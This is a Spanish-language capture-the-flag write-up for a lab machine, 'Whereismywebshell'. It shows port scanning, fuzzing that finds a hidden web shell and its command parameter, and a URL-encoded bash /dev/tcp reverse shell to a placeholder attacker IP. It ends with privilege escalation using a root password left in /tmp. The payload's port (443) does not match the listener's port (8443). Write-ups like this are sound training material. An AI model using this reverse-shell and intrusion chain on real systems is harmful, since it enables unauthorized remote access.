# Máquina Whereismywebshell

#### OS: Linux
#### Tier: Facil
#### IP de ejemplo: 172.17.0.2

## Reconocimiento
comenzamos realizando un escaneo de puertos por tcp con `nmap`:
```
sudo nmap -sS -p- --open --min-rate 5000 -vvv -Pn -n 172.17.0.2
```
```
PORT   STATE SERVICE REASON
80/tcp open  http    syn-ack ttl 64
```
solo puerto 80, alojando una web. 


Al entrar vemos lo siguiente:

![imagen](assets/webshell-front.png)

nada interesante, excepto un comentario abajo

![imagen](assets/webshell-tmp.png)

sin embrgo el directorio /tmp no existe, 
```
❯ curl -I http://172.17.0.2/tmp
HTTP/1.1 404 Not Found
```
así que se referirá a la ruta en el sistema. Para ello tenemos que entrar primero

realicemos fuzzing para encontrar rutas ocultas

un fuzzing estándar con `DirBuster-2007_directory-list-2.3-medium.txt` (220k rutas) no nos devuelve nada. 
```
❯ ffuf -c -ic -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt -u http://172.17.0.2/FUZZ
```

indiquémosle diversas extensiones por si se alojan archivos específicos
```
❯ ffuf -c -ic -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt -u http://172.17.0.2/FUZZ -e .php,.html,.txt
```

![imagen](assets/webshell-fuzz.png)

aquí ya nos muestra más resultados: `shell.php` y `warning.html`. entremos en el primero

![imagen](assets/webshell-warn.png)

se referirá a la shell.php, si bajo esa ruta probamos el típico `http://172.17.0.2/shell.php?cmd=id` da el mismo error 500. Hagamos fuzzing de parámetros para tratar de descubrir el parámetro en uso con una wordlist específica de palabras: `/usr/share/seclists/Discovery/Web-Content/raft-medium-words-lowercase.txt`

los parámetros inexistentes devuelven el código 500, además de 0 como tamaño. 

![imagen](assets/webshell-500.png)

Filtrémoslo con el argumento -fs 0 en ffuf
```
❯ ffuf -c -ic -w /usr/share/seclists/Discovery/Web-Content/raft-medium-words-lowercase.txt -u http://172.17.0.2/shell.php\?FUZZ\=id -fs 0
```

y obtenemos un resultado

```
parameter               [Status: 200, Size: 66, Words: 3, Lines: 3, Duration: 22ms]
```

probemos e ejecutar un comando con ese parámetro
```
❯ curl -s http://172.17.0.2/shell.php\?parameter\=id
<pre>uid=33(www-data) gid=33(www-data) groups=33(www-data)
</pre>
```
podemos usar html2text para parsear el output correctamente
```
❯ curl -s http://172.17.0.2/shell.php\?parameter\=id | html2text
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

## Initial Infiltration

para establecer una reverse shell usaremos el método de `/dev/tcp`, URL encodeando:

```
bash%20-c%20%27bash%20-i%20%3E%26%20%2Fdev%2Ftcp%2FTU_IP%2F443%200%3E%261%27
```

establecemos un listener con `netcat` en el puerto 8443 y damos al enter en el navegador para iniciar la shell
```
❯ nc -lvnp 8443
Listening on 0.0.0.0 8443
Connection received on 172.17.0.2 59482
bash: cannot set terminal process group (23): Inappropriate ioctl for device
bash: no job control in this shell
www-data@0c8af0787065:/var/www/html$ 
```

y estabilizamos la shell

1. `script /dev/null -c bash` -> inicia una pseudo consola. Output esperado: Script started, output log file is '/dev/null'.
2. Pulsar Ctrl + z, esto deja la shell en el background y nos permite tratar la tty
3. tratar la tty desde nuestra shell, la que sale tras hacer el paso anterior: stty raw -echo;fg
4. escribimos `reset xterm` para resetear la terminal y obtener una xterm


## Privilege Escalation

si recordamos, en la web aparecía "Guardo un secretito en /tmp ;)". Revisémoslo
```
www-data@0c8af0787065:/var/www/html$ ls -la /tmp
...
-rw-r--r-- 1 root root   21 Apr 12  2024 .secret.txt
```
leámoslo
```
www-data@0c8af0787065:/tmp$ cd /tmp && cat .secret.txt 
contraseñaderoot123
```
probamos a ver si es la contraseña de root
```
www-data@0c8af0787065:/tmp$ su root
Password: 
root@0c8af0787065:/tmp# id
uid=0(root) gid=0(root) groups=0(root)
```


#### Resumen: parameter fuzzing, inf. leakeage

